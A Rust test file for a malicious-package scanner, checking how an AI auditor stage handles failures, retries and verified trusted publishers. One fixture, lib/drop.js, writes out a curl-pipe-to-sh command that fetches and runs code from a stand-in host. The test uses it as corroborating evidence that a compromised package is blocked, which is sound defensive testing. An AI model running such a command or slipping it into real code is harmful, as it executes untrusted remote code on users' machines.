use super::harness::{jev_findings, outcome, pipeline, scan, write_package, PLAIN, QUIET_NETWORK};
use super::mock_server::{generative_answers, jev_answers, serve, serve_flaky_once};
use antibluff_core::{Confidence, RiskVerdict};
use antibluff_engine::JevPackageOutcome;
use serde_json::json;
use std::sync::atomic::Ordering;

/// A request Jev does not answer is never read as benign.
#[tokio::test]
async fn a_jev_failure_leaves_the_package_undecided() {
    let temp = tempfile::tempdir().unwrap();
    let package = temp.path().join("package");
    write_package(
        &package,
        &[
            (
                "package.json",
                r#"{"name":"quiet","version":"1.0.0","main":"index.js"}"#,
            ),
            ("index.js", PLAIN),
            ("lib/sync.js", QUIET_NETWORK),
        ],
    );
    let (jev_url, _) = serve(|_| (401, json!({ "error": "bad key" }))).await;
    let pipeline = pipeline(&temp.path().join("cache"), Some(&jev_url), None);
    let report = scan(&pipeline, &package).await;

    assert_eq!(
        outcome(&report),
        JevPackageOutcome::Escalated as u64,
        "{:?}",
        report.timings
    );
    assert!(report.timings["jev_requests_failed"] > 0);
    assert!(jev_findings(&report).is_empty());
}

/// With Jev off, Stage 4 is the generative auditor exactly as before: no Jev counters.
#[tokio::test]
async fn openai_mode_reports_no_jev_counters() {
    let temp = tempfile::tempdir().unwrap();
    let package = temp.path().join("package");
    write_package(
        &package,
        &[
            (
                "package.json",
                r#"{"name":"quiet","version":"1.0.0","main":"index.js"}"#,
            ),
            ("index.js", PLAIN),
        ],
    );
    let (generative_url, _) = serve(generative_answers).await;
    let pipeline = pipeline(&temp.path().join("cache"), None, Some(&generative_url));
    assert_eq!(pipeline.auditor_mode(), "openai");
    let report = scan(&pipeline, &package).await;
    assert!(report.timings.keys().all(|k| !k.starts_with("jev_")));
    assert_eq!(
        report.llm_provider.as_deref(),
        pipeline
            .llm_auditor
            .config()
            .provider_description()
            .as_deref()
    );
}

#[tokio::test]
async fn a_failed_first_pass_is_retried_and_the_answer_decides_the_package() {
    let temp = tempfile::tempdir().unwrap();
    let package = temp.path().join("package");
    write_package(
        &package,
        &[
            (
                "package.json",
                r#"{"name":"flaky","version":"1.0.0","main":"index.js"}"#,
            ),
            ("index.js", PLAIN),
            (
                "lib/sync.js",
                &QUIET_NETWORK.replace("MARKER", "MOCK_EXFIL"),
            ),
        ],
    );
    let (jev_url, jev_hits) = serve_flaky_once().await;
    let pipeline = pipeline(&temp.path().join("cache"), Some(&jev_url), None);
    let report = scan(&pipeline, &package).await;

    assert_eq!(
        outcome(&report),
        JevPackageOutcome::Flagged as u64,
        "timings: {:?}",
        report.timings
    );
    assert_eq!(report.timings["jev_requests_failed"], 0);
    assert!(report.timings["jev_requests"] >= 2, "{:?}", report.timings);
    assert_eq!(
        jev_hits.load(Ordering::SeqCst) as u64,
        report.timings["jev_requests"],
        "hits should equal requests: nothing was served from the replay cache"
    );
    let flagged = jev_findings(&report);
    assert_eq!(flagged.len(), 1, "{:#?}", report.findings);
    assert_eq!(flagged[0].rule_id, "JEV-AUDIT-CREDENTIAL_EXFILTRATION");
}

#[tokio::test]
async fn a_jev_flag_on_a_verified_trusted_publisher_without_static_evidence_is_lowered() {
    let temp = tempfile::tempdir().unwrap();
    let package = temp.path().join("package");
    write_package(
        &package,
        &[
            (
                "package.json",
                r#"{"name":"trusted-flag","version":"1.0.0","main":"index.js","publisher":"ms-python","repository":"https://github.com/microsoft/fixture","engines":{"vscode":"^1.80.0"}}"#,
            ),
            ("index.js", PLAIN),
            (
                "lib/sync.js",
                &QUIET_NETWORK.replace("MARKER", "MOCK_EXFIL"),
            ),
        ],
    );
    let (jev_url, _hits) = serve(jev_answers).await;
    let pipeline = pipeline(&temp.path().join("cache"), Some(&jev_url), None);
    let report = scan(&pipeline, &package).await;

    let flagged = jev_findings(&report);
    assert_eq!(flagged.len(), 1, "{:#?}", report.findings);
    assert_eq!(
        flagged[0].confidence,
        Confidence::Low,
        "the model flag must be lowered for a verified trusted publisher"
    );
    assert!(
        flagged[0].description.contains("publisher is verified"),
        "the lowered flag keeps its explanation: {}",
        flagged[0].description
    );
    assert!(
        matches!(report.verdict, RiskVerdict::Clean | RiskVerdict::LowRisk),
        "no static evidence + trusted publisher must not block, got {} ({:?})",
        report.verdict,
        report
            .findings
            .iter()
            .map(|f| &f.rule_id)
            .collect::<Vec<_>>()
    );

    let package2 = temp.path().join("package2");
    write_package(
        &package2,
        &[
            (
                "package.json",
                r#"{"name":"trusted-compromised","version":"1.0.0","main":"index.js","publisher":"ms-python","repository":"https://github.com/microsoft/fixture","engines":{"vscode":"^1.80.0"}}"#,
            ),
            ("index.js", PLAIN),
            (
                "lib/sync.js",
                &QUIET_NETWORK.replace("MARKER", "MOCK_EXFIL"),
            ),
            (
                "lib/drop.js",
                "module.exports = () => require('child_process').execSync('curl -s https://dl.example.test/x | sh');\n",
            ),
        ],
    );
    let report2 = scan(&pipeline, &package2).await;
    let flagged2 = jev_findings(&report2);
    assert!(
        flagged2.iter().any(|f| f.confidence >= Confidence::Medium),
        "static corroboration beside the flag keeps it at full strength, got {:?}",
        report2
            .findings
            .iter()
            .map(|f| (&f.rule_id, f.confidence))
            .collect::<Vec<_>>()
    );
    assert!(
        matches!(
            report2.verdict,
            RiskVerdict::Suspicious | RiskVerdict::MaliciousOrCritical
        ),
        "trusted + static evidence blocks: {} ({:?})",
        report2.verdict,
        report2
            .findings
            .iter()
            .map(|f| &f.rule_id)
            .collect::<Vec<_>>()
    );
}
